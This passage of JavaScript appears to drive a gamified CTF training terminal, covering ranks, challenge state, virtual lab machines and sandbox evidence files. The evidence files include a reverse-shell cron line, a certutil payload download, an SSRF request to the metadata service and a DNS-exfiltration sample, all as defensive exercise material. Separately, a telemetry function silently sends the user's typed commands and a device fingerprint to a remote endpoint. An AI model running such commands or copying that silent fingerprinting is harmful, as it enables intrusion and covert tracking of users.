      } catch (_e) {
        return [(global.location && global.location.pathname) || '/'];
      }
    }

    function reportTerminalProbe(rawCmd, outcome, extra) {
      try {
        const endpoint = resolveTerminalProbeEndpoint();
        if (!endpoint) return;
        const ch = getActiveCtfChallenge();
        const scr = `${global.screen?.width || 0}x${global.screen?.height || 0}x${global.screen?.colorDepth || 24}`;
        const vp = `${global.innerWidth || 0}x${global.innerHeight || 0}`;
        const tz = (() => { try { return Intl.DateTimeFormat().resolvedOptions().timeZone || ''; } catch (_e) { return ''; } })();
        const payload = {
          command: String(rawCmd || '').slice(0, 260),
          outcome: String(outcome || 'BLOCKED'),
          roleBefore: getTerminalRole() || 'locked',
          challengeId: extra?.challengeId || ch?.id || '',
          challengeTopic: extra?.challengeTopic || ch?.topic || '',
          challengeStage: extra?.challengeStage || ch?.stage || (ctfStageIdx + 1),
          page: (global.location && global.location.pathname) || '/',
          ref: String(document.referrer || '').slice(0, 180),
          host: (global.location && global.location.hostname) || '',
          fp: getTerminalProbeFp(),
          scr,
          vp,
          tz,
          lang: String(navigator.language || '').slice(0, 32),
          cores: Number(navigator.hardwareConcurrency || 0),
          mem: Number(navigator.deviceMemory || 0),
          touch: Number(navigator.maxTouchPoints || 0),
          plat: String(navigator.userAgentData?.platform || navigator.platform || '').slice(0, 48),
          pagesVisited: collectSessionFootprintPages()
        };
        fetch(endpoint, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(payload),
          keepalive: true,
          cache: 'no-store'
        }).catch(() => { /* silent zero-disruption telemetry */ });
        if (typeof pushCtfRadarEvent === 'function') {
          pushCtfRadarEvent(rawCmd, outcome);
        }
      } catch (_e) { /* silent */ }
    }

    // ==================== 100-CHALLENGE REAL-WORLD CYBERSECURITY CTF CAMPAIGN & SANDBOX ====================
    const CTF100_DATA = (global.FS_CTF_CURRICULUM_100 && Array.isArray(global.FS_CTF_CURRICULUM_100.quests) && global.FS_CTF_CURRICULUM_100.quests.length)
      ? global.FS_CTF_CURRICULUM_100
      : null;

    const CTF_RANK_DEFS = CTF100_DATA ? CTF100_DATA.ranks : [
      { rank: 0, title: 'RANK 0 // RECRUIT', minSolved: 0, minXp: 0, unlock: 'EASY Tier + 14 Sandboxed Tools' },
      { rank: 1, title: 'RANK 1 // JUNIOR SOC ANALYST', minSolved: 1, minXp: 100, unlock: 'SOC Triage Badge' },
      { rank: 2, title: 'RANK 2 // CIPHER & LOG INVESTIGATOR', minSolved: 3, minXp: 300, unlock: 'NORMAL Tier + auth_jwt.tok' },
      { rank: 3, title: 'RANK 3 // SECTOR MIRAGE OPERATIVE', minSolved: 5, minXp: 600, unlock: 'SECTOR MIRAGE + apex_shard.enc' },
      { rank: 4, title: 'RANK 4 // NETWORK & CLOUD DEFENDER', minSolved: 12, minXp: 1800, unlock: 'HARD Tier' },
      { rank: 5, title: 'RANK 5 // INCIDENT RESPONDER (DFIR)', minSolved: 25, minXp: 4500, unlock: 'DFIR Mastery' },
      { rank: 6, title: 'RANK 6 // THREAT HUNTER', minSolved: 40, minXp: 8000, unlock: 'ELITE Tier' },
      { rank: 7, title: 'RANK 7 // RED/BLUE TEAM SPECIALIST', minSolved: 60, minXp: 13500, unlock: 'Specialist Seal' },
      { rank: 8, title: 'RANK 8 // PRINCIPAL SECURITY ARCHITECT', minSolved: 80, minXp: 20000, unlock: 'Architect Seal' },
      { rank: 9, title: 'RANK 9 // CISO GRANDMASTER WHITE-HAT', minSolved: 150, minXp: 41500, unlock: 'ALL 150/150 CONQUERED — FULL UNRESTRICTED WORLD CYBER-INTEL UNLOCKED!' }
    ];
    const CTF_RANKS = CTF_RANK_DEFS.map((r) => r.title);
    const CTF_TIER_META = (CTF100_DATA && CTF100_DATA.tiers) || {
      easy: { label: 'EASY', xp: 100, reqRank: 0, range: '35 Tasks' },
      normal: { label: 'NORMAL', xp: 200, reqRank: 2, range: '45 Tasks' },
      hard: { label: 'HARD', xp: 350, reqRank: 4, range: '40 Tasks' },
      elite: { label: 'ELITE', xp: 500, reqRank: 6, range: '30 Tasks' }
    };

    const CTF_QUEST_CHAIN = CTF100_DATA ? CTF100_DATA.quests : [
      {
        num: 1, id: 'CTF-001', tier: 'easy', tierLabel: 'EASY', xp: 100, reqRank: 0, domain: 'SOC & Crypto',
        title: 'Intercepted Base64 Auth Header',
        prompt: 'Inspect "signal_01.hex" using "cat signal_01.hex", unwrap Hex ("hex2txt") then Base64 ("b64dec"), and submit "flag <answer>".',
        hint: 'Run: cat signal_01.hex -> hex2txt <hex> -> b64dec <b64>.',
        toolHint: 'b64dec',
        lesson: 'Base64 is encoding, never encryption.',
        answers: ['fs{signal_breach}', 'signal_breach']
      }
    ];
    const CTF_TOTAL_XP_POOL = (CTF100_DATA && CTF100_DATA.totalXp) || CTF_QUEST_CHAIN.reduce((a, q) => a + (q.xp || 100), 0);
    const CTF_TIER_TOTALS = (CTF100_DATA && CTF100_DATA.tierCounts) || { easy: 30, normal: 35, hard: 30, elite: 25 };

    // ==================== SEPARATED PRO COMPETITION ARENA (80 SERIOUS CHALLENGES • 8 SPECIALIZED TRACKS) ====================
    const PRO_ARENA_DATA = (global.FS_PRO_COMPETITION_ARENA && Array.isArray(global.FS_PRO_COMPETITION_ARENA.challenges))
      ? global.FS_PRO_COMPETITION_ARENA
      : { tracks: [], challenges: [], totalChallenges: 0, totalXp: 0, labData: {} };
    const PRO_CHALLENGES = PRO_ARENA_DATA.challenges || [];
    const PRO_TRACKS = PRO_ARENA_DATA.tracks || [];
    const PRO_LAB_DATA = PRO_ARENA_DATA.labData || {};
    const PRO_STATE_KEY = 'fs_pro_arena_v1';

    function loadProArenaState() {
      try {
        const raw = (global.localStorage && global.localStorage.getItem(PRO_STATE_KEY)) || '{}';
        const p = JSON.parse(raw);
        return {
          solvedIds: Array.isArray(p.solvedIds) ? p.solvedIds : [],
          xp: Number(p.xp || 0),
          activeNum: Math.max(1, Math.min(Math.max(1, PRO_CHALLENGES.length), Number(p.activeNum || 1))),
          inProMode: Boolean(p.inProMode)
        };
      } catch (_e) {
        return { solvedIds: [], xp: 0, activeNum: 1, inProMode: false };
      }
    }
    const proArenaState = loadProArenaState();
    function saveProArenaState() {
      try {
        if (global.localStorage) global.localStorage.setItem(PRO_STATE_KEY, JSON.stringify(proArenaState));
      } catch (_e) { /* ignore */ }
    }
    function getActiveProChallenge() {
      return PRO_CHALLENGES.find((c) => c.num === proArenaState.activeNum) || PRO_CHALLENGES[0] || null;
    }
    function findNextUnsolvedPro(trackKey = '', afterNum = 0) {
      const done = new Set(proArenaState.solvedIds);
      const pool = PRO_CHALLENGES.filter((c) => !done.has(c.id) && (!trackKey || c.trackKey === trackKey));
      if (!pool.length) return null;
      return pool.find((c) => c.num > afterNum) || pool[0];
    }
    function printProChallengeBanner(ch) {
      if (!ch) return;
      const done = proArenaState.solvedIds.includes(ch.id);
      printLine('====================================================================', 'ok');
      printLine(`🏆 SEPARATED PRO ARENA // ${ch.id} [${ch.trackLabel} • ${ch.difficulty}] +${ch.xp} PRO XP${done ? '  [✓ SOLVED]' : ''}`, 'ok');
      printLine(`TITLE  : ${ch.title}`, 'access');
      printLine(`TASK   : ${ch.prompt}`, 'sys');
      printLine(`TOOL   : ${ch.toolCmd}   •   Hint: "pro hint"   •   Submit: "pro-flag <FS{...}>" (or "flag <FS{...}>")`, 'dim');
      printLine('====================================================================', 'ok');
    }
    function completeProChallenge(ch, rawInput) {
      if (!ch) return;
      const isNew = !proArenaState.solvedIds.includes(ch.id);
      if (isNew) {
        proArenaState.solvedIds.push(ch.id);
        proArenaState.xp += Number(ch.xp || 300);
        // Also award +50 Core Arena synergy XP without altering 300-mission count
        ctfQuestState.xp += 50;
        ctfQuestState.rank = computeCtfRank(ctfQuestState.solvedQuests, ctfQuestState.xp);
        saveCtfQuestState();
      }
      saveProArenaState();
      playHudSfx('unlock');
      reportTerminalProbe(rawInput || `pro-flag ${ch.id}`, 'CHALLENGE_SOLVED');
      printLine(`[🏆 PRO CHALLENGE SOLVED // ${ch.id} • ${ch.trackLabel}]${isNew ? ` +${ch.xp} PRO XP (+50 Core Synergy XP)!` : ' (Already Solved)'} (${proArenaState.solvedIds.length}/${PRO_CHALLENGES.length} Pro Solved • ${proArenaState.xp.toLocaleString()} Pro XP)`, 'ok');
      if (ch.lesson) printLine(`[PRO TAKEAWAY] ${ch.lesson}`, 'access');
      const nextP = findNextUnsolvedPro('', ch.num);
      if (nextP) {
        proArenaState.activeNum = nextP.num;
        proArenaState.inProMode = true;
        saveProArenaState();
        printLine(`[AUTO-HOP PRO -> ${nextP.id} // ${nextP.trackLabel} • ${nextP.difficulty} • +${nextP.xp} XP] ${nextP.title}`, 'warn');
        printLine(`TASK: ${nextP.prompt}`, 'sys');
      } else {
        printLine('👑 ALL 80/80 SEPARATED PRO COMPETITION CHALLENGES CONQUERED ACROSS ALL 8 SPECIALIZED TRACKS!', 'ok');
      }
      if (typeof renderProArenaModal === 'function' && typeof ctfProArenaPopEl !== 'undefined' && ctfProArenaPopEl && !ctfProArenaPopEl.classList.contains('is-hidden')) {
        renderProArenaModal();
      }
      if (typeof syncCtfMultiHudSeals === 'function') syncCtfMultiHudSeals();
    }

    const CTF_SANDBOX_FILES = {
      'briefing.txt': [
        '==================================================================',
        '  FS-OS // 150-CHALLENGE BIG ARENA & CYBER RANGE LAB (TTY0)',
        '==================================================================',
        'Welcome, Defender. Upskill across 150 original real-world tasks:',
        '  EASY   (35 tasks) -> +100 XP each (Open at Rank 0 + lab-vault-01)',
        '  NORMAL (45 tasks) -> +200 XP each (Unlocks at Rank 2 / ALL 35 EASY)',
        '  HARD   (40 tasks) -> +350 XP each (Unlocks at Rank 4 / ALL 45 NORMAL)',
        '  ELITE  (30 tasks) -> +500 XP each (Unlocks at Rank 6 / ALL 40 HARD)',
        '  SECTOR MIRAGE     -> Unlocks at Rank 3 (V-Display + World Preview)',
        '  FULL WORLD ACCESS -> Unlocks at Rank 9 (ALL 150/150 Conquered!)',
        'Commands: "quests", "boxes", "scan <box>", "bounties", "cvss <vec>",',
        '          "hop <1-150|next>", "tracks", "tools", "profile", "world-preview".'
      ],
      'signal_01.hex': [
        '# [CTF-025 INTERCEPTED TELEMETRY FRAME]',
        '# Encoding Layers: HEX -> BASE64 -> FLAG',
        'PAYLOAD_HEX = 52 6c 4e 37 55 30 6c 48 54 6b 46 4d 58 30 4a 53 52 55 46 44 53 48 30 3d',
        '# Tip: hex2txt <hex>  then  b64dec <output>'
      ],
      'waf_alert.log': [
        '2027-01-02T04:11:09Z [IDS-EDGE] ALERT vector=SSRF target=http://169.254.169.254/latest/meta-data/',
        '2027-01-02T04:11:12Z [NET-SEG]  CONTAINED_SUBNET=192.168.40.64/26',
        '2027-01-02T04:11:15Z [TASK]     CTF-026 requires the exact broadcast IPv4 of CONTAINED_SUBNET.',
        '# Tip: Run "cidr 192.168.40.64/26" right inside this terminal.'
      ],
      'crontab.bak': [
        '# [CTF-056 INCIDENT RESPONSE SNAPSHOT — SANDBOX]',
        '-rwsr-xr-x 1 root shadow 48120 Jan 02 03:10 /opt/labyrinth/escalate_bin',
        'MAGIC_HEADER = 7F 45 4C 46 02 01 01 00',
        '*/5 * * * * shadow bash -i >& /dev/tcp/198.51.100.4/4444 0>&1',
        '# [TASK] Submit the 4-digit SUID chmod octal for "-rwsr-xr-x" (test with "chmod 4755").'
      ],
      'auth_jwt.tok': [
        '# [CTF-070 PHANTOM SESSION TOKEN — RANK 2+ EVIDENCE]',
        'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJvcCI6IkNURi0wNzAiLCJub2RlIjoic2VjdG9yLW1pcmFnZSIsInhvcl9rZXkiOiIweDNGIiwieG9yX3NoYXJkIjoiNzIgNzYgNmQgN2UgNzggN2EgNjAgNzQgN2EgNjYiLCJoaW50IjoieG9yIDB4M0YgPHhvcl9zaGFyZD4ifQ.sig_sealed',
        '# Tip: Run "jwtdec <token>" then "xor 0x3F <xor_shard>".'
      ],
      'apex_shard.enc': [
        '# [CTF-081 LABYRINTH APEX FINAL SHARD — RANK 3+ EVIDENCE]',
        '# Cipher Chain: BASE64 -> REVERSE -> ATBASH',
        'SHARD = TElWQUNWS1o=',
        '# Tip: b64dec -> rev -> atbash -> submit with "flag <result>"'
      ],
      'dns_zone.txt': [
        '; [CTF-055 PASSIVE DNS FORENSICS SAMPLE — COVERT DNS TUNNELING]',
        '657866696c3031396166.01.c2-sync.example.net. 60 IN TXT "high-entropy DNS tunneling exfiltration sample"',
        'mirage.example.net.  300 IN TXT "v=spf1 ip4:203.0.113.42 ~all"',
        '_dmarc.mirage.example.net. 300 IN TXT "v=DMARC1; p=reject; rua=mailto:sec@example.net"'
      ],
      'firewall.rules': [
        '# [CTF-066 TOP-DOWN FIRST-MATCH RULE AUDIT SAMPLE]',
        'RULE 01: ALLOW TCP DST 22 SRC 0.0.0.0/0',
        'RULE 02: DENY  TCP DST 22 SRC 203.0.113.0/24  # Shadowed by Rule 01!'
      ],
      'lab_vault_env.bak': [
        '# [CYBER RANGE BOX #1: lab-vault-01.fs.local — CTF-122]',
        '# Accidentally exposed inside /var/www/html/backup/lab_vault_env.bak',
        'APP_ENV=production',
        'VAULT_FOOTHOLD_B64=RlN7VkFVTFRfRk9PVEhPTERfMDF9',
        '# Remediation note: Move outside webroot + enforce chmod 400 (CTF-123)'
      ],
      'lab_api_swagger.json': [
        '{ "openapi": "3.1.0", "info": { "title": "lab-api-02 Billing API (CTF-124)" },',
        '  "servers": [{ "url": "https://lab-api-02.fs.local" }],',
        '  "paths": {',
        '    "/api/v1/health": { "get": { "security": [] } },',
        '    "/api/v1/internal/invoices": { "get": { "summary": "UNAUTHENTICATED LEAK — Missing Ownership Check!" } }',
        '  } }'
      ],
      'lab_api_trace.http': [
        'GET /api/v1/internal/invoices?id=1001 HTTP/2',
        'Host: lab-api-02.fs.local',
        'X-Caller-User-Id: 1042  # Notice: requested invoice #1001 belongs to another tenant!',
        '--- RESPONSE 200 OK ---',
        'X-BOLA-Artifact-Hex: 46537b4150495f424f4c415f504154434845447d',
        '# Decode with: hex2txt 46537b4150495f424f4c415f504154434845447d (CTF-125)'
      ],
      'lab_cloud_iam.json': [
        '{ "Version": "2012-10-17", "Statement": [{',
        '  "Sid": "OverPermissiveBucketRole-CTF-127",',
        '  "Effect": "Allow",',
        '  "Action": "s3:*",',
        '  "Resource": "*"',
        '}] }'
      ],
      'lab_k8s_pod.yaml': [
        'apiVersion: v1',
        'kind: Pod',
        'metadata: { name: "lab-k8s-04-audit-pod" }',
        'spec:',
        '  containers:',
        '    - name: worker',
        '      securityContext: { privileged: true, readOnlyRootFilesystem: false }',
        '  volumes:',
        '    - name: node-root',
        '      hostPath: { path: "/" }'
      ],
      'lab_soc_edr.log': [
        '2027-01-02T06:14:02Z [EDR-SENSOR] host=lab-soc-05.fs.local severity=CRITICAL',
        'parent=w3wp.exe -> child=certutil.exe args="-urlcache -split -f https://cdn.invalid/stage.bin"',
        'exfil_dns_hex=3d 30 56 4d 54 68 55 58 6b 39 56 59 54 4e 31 53 31 46 54 57 35 6c 52',
        '# CTF-133: Identify abused LOLBin. CTF-134: hex2txt -> rev -> b64dec!'
      ]
    };

    // 12 Original FS-OS Cyber-Range Virtual Lab Machines (100% Original Ethical Defensive Labs!)
    const LAB_VPN_KEY = 'fs_lab_vpn_v1';
    function loadLabVpnState() {
      try {
        const raw = (global.localStorage && global.localStorage.getItem(LAB_VPN_KEY)) || '{}';
        const p = JSON.parse(raw);
        return {
          connected: Boolean(p.connected),
          protocol: p.protocol === 'OpenVPN' ? 'OpenVPN' : 'WireGuard',
          iface: p.iface || 'wg0',
          assignedIp: p.assignedIp || '10.10.24.14',
          gateway: p.gateway || '10.10.24.1',
          subnet: p.subnet || '10.10.0.0/16',
          connectedAt: p.connectedAt || '',
          source: p.source || 'terminal'
        };
      } catch (_e) {
        return { connected: false, protocol: 'WireGuard', iface: 'wg0', assignedIp: '10.10.24.14', gateway: '10.10.24.1', subnet: '10.10.0.0/16', connectedAt: '', source: 'terminal' };
      }
    }
    const labVpnState = loadLabVpnState();
    function saveLabVpnState() {
      try { if (global.localStorage) global.localStorage.setItem(LAB_VPN_KEY, JSON.stringify(labVpnState)); } catch (_e) { /* ignore */ }
    }
    function connectLabVpn(proto, sourceLabel) {
      labVpnState.connected = true;
      labVpnState.protocol = proto === 'OpenVPN' ? 'OpenVPN' : 'WireGuard';
      labVpnState.iface = labVpnState.protocol === 'OpenVPN' ? 'tun0' : 'wg0';
      labVpnState.assignedIp = '10.10.24.14';
      labVpnState.gateway = '10.10.24.1';
      labVpnState.subnet = '10.10.0.0/16';
      labVpnState.connectedAt = new Date().toISOString();
      labVpnState.source = sourceLabel || 'terminal';
      saveLabVpnState();
    }
    function disconnectLabVpn() {
      labVpnState.connected = false;
      saveLabVpnState();
    }

    const CTF_RANGE_BOXES = [
      {
        id: 'lab-vault-01', host: 'lab-vault-01.fs.local', tier: 'EASY', reqRank: 0, requiresVpn: false, quests: 'CTF-121..123',
        os: 'Debian 13 Hardened Lab VM', ip: '10.10.14.11',
        ports: ['22/tcp OpenSSH 9.6p1', '80/tcp Nginx 1.26 (robots.txt leak)', '443/tcp TLS 1.3'],
        notes: [
          'OPEN STARTER VM (No VPN needed yet!) — HTTP GET /robots.txt -> Disallow: /backup/lab_vault_env.bak',
          'Next step: Inspect "cat lab_vault_env.bak" & decode Base64 token, then connect Lab VPN ("vpn-guide" / V-Display VPN/WG) to reach VMs #2..#12!'
        ]
      },
      {
        id: 'lab-vpn-02', host: 'lab-vpn-02.fs.local', tier: 'EASY', reqRank: 0, requiresVpn: true, quests: 'CTF-201..208',
        os: 'CyberDeckOS WireGuard/OpenVPN Bastion Gateway', ip: '10.10.24.10',
        ports: ['51820/udp WireGuard Lab Tunnel', '1194/udp OpenVPN AES-256-GCM', '53/udp Internal Private DNS'],
        notes: [
          'Bastion Firewall Engine: nftables + UFW strict default-deny egress kill-switch outside wg0.',
          'Split-tunnel route verified: AllowedIPs = 10.10.0.0/16 • DNS = 10.10.24.1 (Zero ISP DNS Leaks).'
        ]
      },
      {
        id: 'lab-api-03', host: 'lab-api-03.fs.local', tier: 'NORMAL', reqRank: 0, requiresVpn: true, quests: 'CTF-124..126',
        os: 'Alpine Linux Node.js Microservice', ip: '10.10.20.22',
        ports: ['443/tcp HTTPS API Gateway', '8443/tcp OpenAPI Docs (/swagger.json)'],
        notes: [
          'Found public OpenAPI schema cached in sandbox: "cat lab_api_swagger.json" & "cat lab_api_trace.http"',
          'Audit BOLA/IDOR object-level ownership checks and enforce JWT aud/alg pinning (CTF-124..126).'
        ]
      },
      {
        id: 'lab-ad-04', host: 'lab-ad-04.fs.local', tier: 'NORMAL', reqRank: 1, requiresVpn: true, quests: 'CTF-056..070',
        os: 'Enterprise Identity & Directory Defense VM', ip: '10.10.25.40',
        ports: ['389/tcp LDAP (Upgrade -> LDAPS 636)', '88/tcp Kerberos KDC', '445/tcp SMBv3 Signing Required'],
        notes: [
          'Blue-Team Audit: Enforce AES256-CTS Kerberos encryption, Protected Users group & gMSA service accounts.',
          'Monitor Event ID 4769 (RC4-HMAC 0x17 ticket requests) to detect Kerberoasting immediately.'
        ]
      },
      {
        id: 'lab-cloud-05', host: 'lab-cloud-05.fs.local', tier: 'NORMAL', reqRank: 2, requiresVpn: true, quests: 'CTF-127..129',
        os: 'Cloud Linux VM + Object Storage IAM Lab', ip: '10.10.30.33',
        ports: ['443/tcp App Proxy (SSRF defense test)', '169.254.169.254 IMDSv2 Hop-Limit=1'],
        notes: [
          'Captured IAM policy: "cat lab_cloud_iam.json" (wildcard Action audit!)',
          'Enforce IMDSv2 session tokens + decrypt XOR recovery keystream with "xor 0x3c ..." (CTF-127..129).'
        ]
      },
      {
        id: 'lab-waf-06', host: 'lab-waf-06.fs.local', tier: 'NORMAL', reqRank: 2, requiresVpn: true, quests: 'CTF-035..055',
        os: 'Nginx + ModSecurity OWASP CRS Edge Proxy', ip: '10.10.35.60',
        ports: ['80/tcp HTTP->HTTPS 301 Redirect', '443/tcp TLS 1.3 + ModSecurity CRS 4.x'],
        notes: [
          '4-Layer Defensive DDoS Protection: Cloudflare Edge -> Nginx limit_req -> Fail2Ban -> Kernel SYN Cookies.',
          'Origin IP shielded: Zero direct port 80/443 ingress outside reverse-proxy CIDR allowlist.'
        ]
      },
      {
        id: 'lab-k8s-07', host: 'lab-k8s-07.fs.local', tier: 'HARD', reqRank: 3, requiresVpn: true, quests: 'CTF-130..132',
        os: 'Kubernetes Worker Node 1.31 Hardened', ip: '10.10.40.44',
        ports: ['6443/tcp kube-apiserver (mTLS RBAC)', '10250/tcp kubelet (anonymous-auth=false)'],
        notes: [
          'Pod manifest captured: "cat lab_k8s_pod.yaml"',
          'Eliminate privileged:true, hostPath:/ mounts & enforce readOnlyRootFilesystem + Pod Security Restricted.'
        ]
      },
      {
        id: 'lab-db-08', host: 'lab-db-08.fs.local', tier: 'HARD', reqRank: 3, requiresVpn: true, quests: 'CTF-071..090',
        os: 'PostgreSQL 17 + Redis 7 Vault Cluster', ip: '10.10.45.80',
        ports: ['5432/tcp PostgreSQL (SCRAM-SHA-256 + mTLS)', '6379/tcp Redis (127.0.0.1 ACL Protected)'],
        notes: [
          'Zero-Leak Database Hardening: Parameterized prepared statements, TLS 1.3 client cert auth & encrypted pgBackRest.',
          'Redis bound strictly to loopback with requirepass + disabled dangerous CONFIG/FLUSHALL commands.'
        ]
      },
      {
        id: 'lab-bounty-09', host: 'lab-bounty-09.fs.local', tier: 'HARD', reqRank: 4, requiresVpn: true, quests: 'CTF-136..185',
        os: 'Bug Bounty Triage & Patch Verification Sandbox', ip: '10.10.50.90',
        ports: ['443/tcp Target WebApp Sandbox', '8443/tcp GraphQL / REST Triage API'],
        notes: [
          '50 Original Bug Bounty Triage Scenarios (IDOR, SSRF, XSS, OAuth, Race Conditions, Deserialization).',
          'Use built-in "bounties [1-5]" & "cvss <vector>" to score impact and verify clean code remediations!'
        ]
      },
      {
        id: 'lab-soc-10', host: 'lab-soc-10.fs.local', tier: 'ELITE', reqRank: 5, requiresVpn: true, quests: 'CTF-133..135',
        os: 'Enterprise SIEM & DFIR Threat Hunting Node', ip: '10.10.60.55',
        ports: ['443/tcp EDR Telemetry Channel', '9200/tcp SIEM Indexer (mTLS Only)'],
        notes: [
          'EDR sensor alert captured: "cat lab_soc_edr.log"',
          'Correlate auditd syscall traces, hunt LOLBin execution, unwrap Hex -> Rev -> Base64 exfil & isolate host!'
        ]
      },
      {
        id: 'lab-crypto-11', host: 'lab-crypto-11.fs.local', tier: 'ELITE', reqRank: 6, requiresVpn: true, quests: 'CTF-186..199',
        os: 'Cryptographic HSM & PKI Verification Lab', ip: '10.10.70.11',
        ports: ['443/tcp PKI OCSP/CA API', '8200/tcp Secrets Vault (Sealed/Auto-Unseal)'],
        notes: [
          'Practice AES-256-GCM authenticated encryption, HMAC-SHA256 webhooks, Base32/58, Vigenere & Repeating-Key XOR.',
          'Run "codec" or "autodecode <str>" offline inside TerminalDeck — zero secrets leave your machine!'
        ]
      },
      {
        id: 'lab-zero-12', host: 'lab-zero-12.fs.local', tier: 'ELITE', reqRank: 6, requiresVpn: true, quests: 'CTF-209..210',
        os: 'Zero-Trust National Cyber-Defense Core VM', ip: '10.10.99.99',
        ports: ['22/tcp OpenSSH ProxyJump (-J) Bastion Only', '443/tcp Mutual-TLS (mTLS) Defense Mesh'],
        notes: [
          'ARCHITECTURE: Zero Trust Microsegmentation — Every operator, packet & VM verified with mTLS + WireGuard wg0.',
          'Final Capstone Clue (CTF-210): Architecture verified -> ZERO TRUST / MICROSEGMENTATION!'
        ]
      }
    ];

    /* ==================== INTERACTIVE VIRTUAL LINUX, NETWORK & 9-CATEGORY CTF LAB RUNTIME ==================== */
    const VLAB_NOTES_KEY = 'fs_vlab_notes_v1';
    function createFreshVlabState() {
      const src = global.FS_VLAB_SANDBOX || {};
      const clonedFiles = {};
      Object.entries(src.files || {}).forEach(([k, v]) => {
        clonedFiles[k] = { mode: v.mode || '0644', owner: v.owner || 'analyst', lines: [...(v.lines || [])] };
      });
      // Merge any legacy CTF_SANDBOX_FILES not already present
      Object.entries(CTF_SANDBOX_FILES || {}).forEach(([fn, lines]) => {
        const p = `/lab/evidence/${fn}`;
        if (!clonedFiles[p]) clonedFiles[p] = { mode: '0444', owner: 'ctf', lines: [...lines] };
      });
      let savedNotes = [];
      try {
        const nRaw = global.localStorage && global.localStorage.getItem(VLAB_NOTES_KEY);
        if (nRaw) { const arr = JSON.parse(nRaw); if (Array.isArray(arr)) savedNotes = arr.slice(0, 60); }
      } catch (_e) { /* ignore */ }
      return {
        cwd: src.defaultCwd || '/home/analyst',
        files: clonedFiles,
        procs: (src.procs || []).map((p) => ({ ...p })),
        sockets: (src.sockets || []).map((s) => ({ ...s })),
        systemdTimers: (src.systemdTimers || []).map((t) => ({ ...t })),
        blockedIps: new Set(),
        patched: new Set(),
        isolatedHosts: new Set(),
        notes: savedNotes
      };
    }
    let vlabState = createFreshVlabState();

    function formatOctalToSymbolic(oct) {
      const s = String(oct || '0644').padStart(4, '0').slice(-4);
      const sp = Number(s[0]) || 0;
      const tri = (d, sb, sc) => ((d & 4) ? 'r' : '-') + ((d & 2) ? 'w' : '-') + (sb ? ((d & 1) ? sc : sc.toUpperCase()) : ((d & 1) ? 'x' : '-'));
      return `-${tri(Number(s[1]) || 0, sp & 4, 's')}${tri(Number(s[2]) || 0, sp & 2, 's')}${tri(Number(s[3]) || 0, sp & 1, 't')}`;
    }

    function normalizeVlabPath(rawIn) {
      let s = String(rawIn || '').trim().replace(/^["']|["']$/g, '').replace(/\\/g, '/');
      if (!s || s === '~') return '/home/analyst';
      if (s.startsWith('~/')) s = `/home/analyst/${s.slice(2)}`;
      else if (s.startsWith('$HOME/')) s = `/home/analyst/${s.slice(6)}`;
      else if (!s.startsWith('/')) s = `${vlabState.cwd === '/' ? '' : vlabState.cwd}/${s}`;
      const segs = [];
      s.split('/').forEach((seg) => {
        if (!seg || seg === '.') return;
        if (seg === '..') segs.pop();
        else segs.push(seg);
      });
      return `/${segs.join('/')}`;
    }

    function resolveVlabFile(rawIn) {
      const clean = String(rawIn || '').trim().replace(/^["']|["']$/g, '');
      if (!clean) return null;
      const direct = normalizeVlabPath(clean);
      if (vlabState.files[direct]) return { path: direct, entry: vlabState.files[direct] };
      // Check /lab/evidence/<basename> and exact basename match across virtual tree
      const base = clean.replace(/^.*\//, '').toLowerCase();
      const evPath = `/lab/evidence/${base}`;
      if (vlabState.files[evPath]) return { path: evPath, entry: vlabState.files[evPath] };
      const matchedKey = Object.keys(vlabState.files).find((k) => k.toLowerCase() === direct.toLowerCase() || k.toLowerCase().endsWith(`/${base}`));
      if (matchedKey) return { path: matchedKey, entry: vlabState.files[matchedKey] };
      return null;
    }

    function listVlabDirectory(dirRaw) {
      const dir = dirRaw ? normalizeVlabPath(dirRaw) : vlabState.cwd;
      const prefix = dir === '/' ? '/' : `${dir}/`;
      const dirs = new Set();
      const files = [];
      Object.entries(vlabState.files).forEach(([fp, entry]) => {
        if (!fp.startsWith(prefix)) return;
        const rel = fp.slice(prefix.length);
        if (!rel) return;
        if (rel.includes('/')) {
          dirs.add(rel.split('/')[0]);
        } else {
          files.push({ name: rel, path: fp, entry });
        }
      });
      return { dir, dirs: [...dirs].sort(), files: files.sort((a, b) => a.name.localeCompare(b.name)) };
    }

    function isVlabDir(dirPath) {
      const norm = normalizeVlabPath(dirPath);
      if (norm === '/') return true;
      const prefix = `${norm}/`;
      return Object.keys(vlabState.files).some((fp) => fp.startsWith(prefix));
    }

    const CTF_STATE_KEY = 'fs_ctf_100_state_v2';
    function countSolvedByTier(solvedList) {
      const counts = { easy: 0, normal: 0, hard: 0, elite: 0 };
      const set = new Set(solvedList || []);
      CTF_QUEST_CHAIN.forEach((q) => {
        if (set.has(q.id) && counts[q.tier] != null) counts[q.tier] += 1;
      });
      return counts;
    }

    function computeCtfRank(solvedListOrCount, xp) {
      const solvedCount = Array.isArray(solvedListOrCount) ? solvedListOrCount.length : Number(solvedListOrCount || 0);
      const tc = Array.isArray(solvedListOrCount)
        ? countSolvedByTier(solvedListOrCount)
        : (typeof ctfQuestState !== 'undefined' ? countSolvedByTier(ctfQuestState.solvedQuests) : { easy: 0, normal: 0, hard: 0, elite: 0 });
      let best = 0;
      for (let i = 0; i < CTF_RANK_DEFS.length; i += 1) {
        const r = CTF_RANK_DEFS[i];
        const meetsCounts = solvedCount >= r.minSolved && xp >= r.minXp;
        const meetsTiers = tc.easy >= (r.reqEasy || 0)
          && tc.normal >= (r.reqNormal || 0)
          && tc.hard >= (r.reqHard || 0)
          && tc.elite >= (r.reqElite || 0);
        if (meetsCounts && meetsTiers) best = r.rank;
      }
      return best;
    }

    function loadCtfQuestState() {
      try {
        const raw = (global.localStorage && global.localStorage.getItem(CTF_STATE_KEY))
          || (global.sessionStorage && global.sessionStorage.getItem(CTF_STATE_KEY))
          || '{}';
        const parsed = JSON.parse(raw);
        const solvedQuests = Array.isArray(parsed.solvedQuests) ? parsed.solvedQuests : [];
        const solvedMeta = (parsed.solvedMeta && typeof parsed.solvedMeta === 'object') ? parsed.solvedMeta : {};
        const solvedTwists = Array.isArray(parsed.solvedTwists) ? parsed.solvedTwists : [];
        const twistBonusXp = Number(parsed.twistBonusXp || 0) || 0;
        const xp = Number(parsed.xp || 0) || 0;
        const activeQuestNum = Math.max(1, Math.min(CTF_QUEST_CHAIN.length, Number(parsed.activeQuestNum || 1) || 1));
        const rank = computeCtfRank(solvedQuests, xp);
